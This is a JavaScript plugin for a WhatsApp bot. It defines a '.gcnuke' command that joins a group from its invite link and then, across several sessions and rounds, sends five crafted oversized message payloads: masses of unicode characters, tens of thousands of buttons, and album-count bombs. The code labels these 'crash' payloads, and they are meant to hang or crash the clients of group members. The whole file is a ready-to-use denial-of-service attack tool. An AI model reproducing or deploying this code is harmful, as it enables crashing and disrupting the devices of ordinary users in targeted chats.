// plugins/gcnuke.js
// Hard GC Hang / Nuke — multi payload + multi round
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) return global.activeSockets;
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
    }
    return out;
}

function extractGroupCode(link) {
    const regex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
    const match = String(link || '').match(regex);
    return match ? match[1] : null;
}

// ===========================================================
// NUCLEAR GROUP PAYLOADS — heavy hang / crash
// ===========================================================
async function sendNukePayload(sock, groupJid) {
    // Payload A — viewOnce + massive unicode + 120k buttons
    await sock.relayMessage(groupJid, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(180000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(180000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 120000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(1200)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(600);

    // Payload B — groupStatusMessageV2 + 100k empty buttons
    await sock.relayMessage(groupJid, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        title: '\u0070'.repeat(60000),
                        subtitle: '\x10'.repeat(60000),
                        bloksWidget: {
                            uuid: '\u200B'.repeat(60000),
                            data: '['.repeat(60001),
                            type: '\u200F'.repeat(60000),
                            fallback: '\u200D'.repeat(60000)
                        }
                    },
                    body: { text: '\u000F' },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 100000 }, () => ({}))
                    }
                }
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(600);

    // Payload C — album bomb
    await sock.relayMessage(groupJid, {
        albumMessage: {
            expectedImageCount: 100000,
            expectedVideoCount: 100000,
            contextInfo: {
                stanzaId: 'h0cmEvcy5qcw==',
                participant: groupJid,
                quotedMessage: { conversation: 'ꦾ'.repeat(120000) }
            }
        }
    }, { noSelfSync: true }).catch(() => {});

    await delay(600);

    // Payload D — pure unicode conversation bomb
    const unicodeBomb = ('\u202E\u200B\u0000\uFEFFꦾ𑇂𑆵𑆴𑆿').repeat(20000);
    await sock.relayMessage(groupJid, {
        conversation: unicodeBomb
    }, { noSelfSync: true }).catch(() => {});

    await delay(400);

    // Payload E — interactiveMessage with huge nativeFlow
    await sock.relayMessage(groupJid, {
        interactiveMessage: {
            body: { text: '‎'.repeat(50000) + unicodeBomb.slice(0, 30000) },
            header: {
                title: 'ꦾ'.repeat(40000),
                subtitle: '𑇂'.repeat(40000)
            },
            nativeFlowMessage: {
                buttons: Array.from({ length: 50000 }, () => ({
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                        display_text: '‎'.repeat(200),
                        url: 'https://wa.me/' + '1'.repeat(200)
                    })
                })),
                version: 3
            }
        }
    }, { noSelfSync: true }).catch(() => {});
}

// ===========================================================
// COMMAND: .gcnuke <grouplink> [rounds]
// ===========================================================
cmd({
    pattern: 'gcnuke',
    alias: ['nukegc', 'gchangx', 'hardhang', 'gccrash'],
    desc: 'Hard GC hang/nuke — multi heavy payloads, multi rounds, multi sessions',
    category: 'crash',
    react: '☢️',
    use: '.gcnuke <grouplink> [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;

    if (!isOwner) return reply('⛔ Sirf owner ke liye hai.');

    const link = args[0];
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 3, 8));

    if (!link) {
        return reply(
            `╭┈───〔 ☢️ *GCNUKE* 〕┈───⊷\n` +
            `┋⋄ ➠ Usage: .gcnuke <grouplink> [rounds]\n` +
            `┋⋄ ➠ Example: .gcnuke https://chat.whatsapp.com/xxxx 4\n` +
            `┋⋄ ➠ Rounds: 1-8 (default 3)\n` +
            `┋⋄ ➠ Heavy multi-payload hang\n` +
            `╰─────────────────────⊷`
        );
    }

    const code = extractGroupCode(link);
    if (!code) return reply('❌ Invalid group link.');

    const sessions = getConnected();
    if (!sessions.length) return reply('❌ Koi active session nahi mila.');

    let statusMsg;
    try {
        statusMsg = await conn.sendMessage(from, {
            text:
                `╭┈───〔 ☢️ *GCNUKE STARTED* 〕┈───⊷\n` +
                `┋⋄ ➠ Link: ${link.slice(0, 50)}...\n` +
                `┋⋄ ➠ Sessions: ${sessions.length}\n` +
                `┋⋄ ➠ Rounds: ${rounds}\n` +
                `┋⋄ ➠ Status: Resolving group...\n` +
                `╰─────────────────────⊷`
        });
    } catch (_) {}

    try {
        // Resolve group JID via first session
        let groupJid = null;
        let groupSubject = 'Unknown';
        let resolvedFrom = 'none';

        for (const { sock, number } of sessions) {
            try {
                const res = await sock.groupAcceptInvite(code).catch(() => null);
                if (res) {
                    groupJid = res;
                    resolvedFrom = 'acceptInvite';
                }
            } catch (_) {}

            if (!groupJid) {
                try {
                    const info = await sock.groupGetInviteInfo(code);
                    if (info && info.id) {
                        groupJid = info.id;
                        groupSubject = info.subject || groupSubject;
                        resolvedFrom = 'inviteInfo';
                    }
                } catch (_) {}
            }

            if (groupJid) break;
        }

        // Fallback: try to construct
        if (!groupJid) {
            try {
                const meta = await sessions[0].sock.groupMetadata(code + '@g.us').catch(() => null);
                if (meta && meta.id) {
                    groupJid = meta.id;
                    groupSubject = meta.subject || groupSubject;
                    resolvedFrom = 'direct';
                }
            } catch (_) {}
        }

        if (!groupJid) {
            const failText =
                `╭┈───〔 ❌ *GCNUKE FAIL* 〕┈───⊷\n` +
                `┋⋄ ➠ Link: ${link}\n` +
                `┋⋄ ➠ Reason: Group JID resolve nahi hua\n` +
                `╰─────────────────────⊷`;
            return conn.sendMessage(from, { text: failText, edit: statusMsg?.key })
                .catch(() => conn.sendMessage(from, { text: failText }));
        }

        let memberCount = 0;
        try {
            const meta = await sessions[0].sock.groupMetadata(groupJid);
            memberCount = meta.participants?.length || 0;
            groupSubject = meta.subject || groupSubject;
        } catch (_) {}

        try {
            await conn.sendMessage(from, {
                text:
                    `╭┈───〔 ☢️ *GCNUKE PROGRESS* 〕┈───⊷\n` +
                    `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
                    `┋⋄ ➠ JID: ${groupJid}\n` +
                    `┋⋄ ➠ Members: ${memberCount}\n` +
                    `┋⋄ ➠ Sessions: ${sessions.length}\n` +
                    `┋⋄ ➠ Rounds: ${rounds}\n` +
                    `┋⋄ ➠ Status: Nuking...\n` +
                    `╰─────────────────────⊷`,
                edit: statusMsg?.key
            }).catch(() => {});
        } catch (_) {}

        let ok = 0, fail = 0;

        for (let round = 0; round < rounds; round++) {
            await Promise.allSettled(sessions.map(async ({ sock, number }) => {
                try {
                    await sendNukePayload(sock, groupJid);
                    ok++;
                    console.log(chalk.green(`☢️ ${number} → nuke round ${round + 1}/${rounds} OK`));
                } catch (err) {
                    fail++;
                    console.log(chalk.red(`⚠️ ${number} → nuke round ${round + 1} fail: ${err.message}`));
                }
            }));
            await delay(1200);
        }

        const summary =
            `╭┈───〔 ✅ *GCNUKE DONE* 〕┈───⊷\n` +
            `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
            `┋⋄ ➠ Group JID: ${groupJid}\n` +
            `┋⋄ ➠ JID Source: ${resolvedFrom}\n` +
            `┋⋄ ➠ Members: ~${memberCount}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Rounds: ${rounds}\n` +
            `┋⋄ ➠ Payloads: ${ok} ✓ | ${fail} ✗\n` +
            `╰─────────────────────⊷`;

        try {
            await conn.sendMessage(from, { text: summary, edit: statusMsg?.key });
        } catch (_) {
            await conn.sendMessage(from, { text: summary });
        }

    } catch (err) {
        console.error('gcnuke error:', err);
        await conn.sendMessage(from, {
            text: `❌ *Error:* ${err.message}`,
            edit: statusMsg?.key
        }).catch(() => {});
    }
});
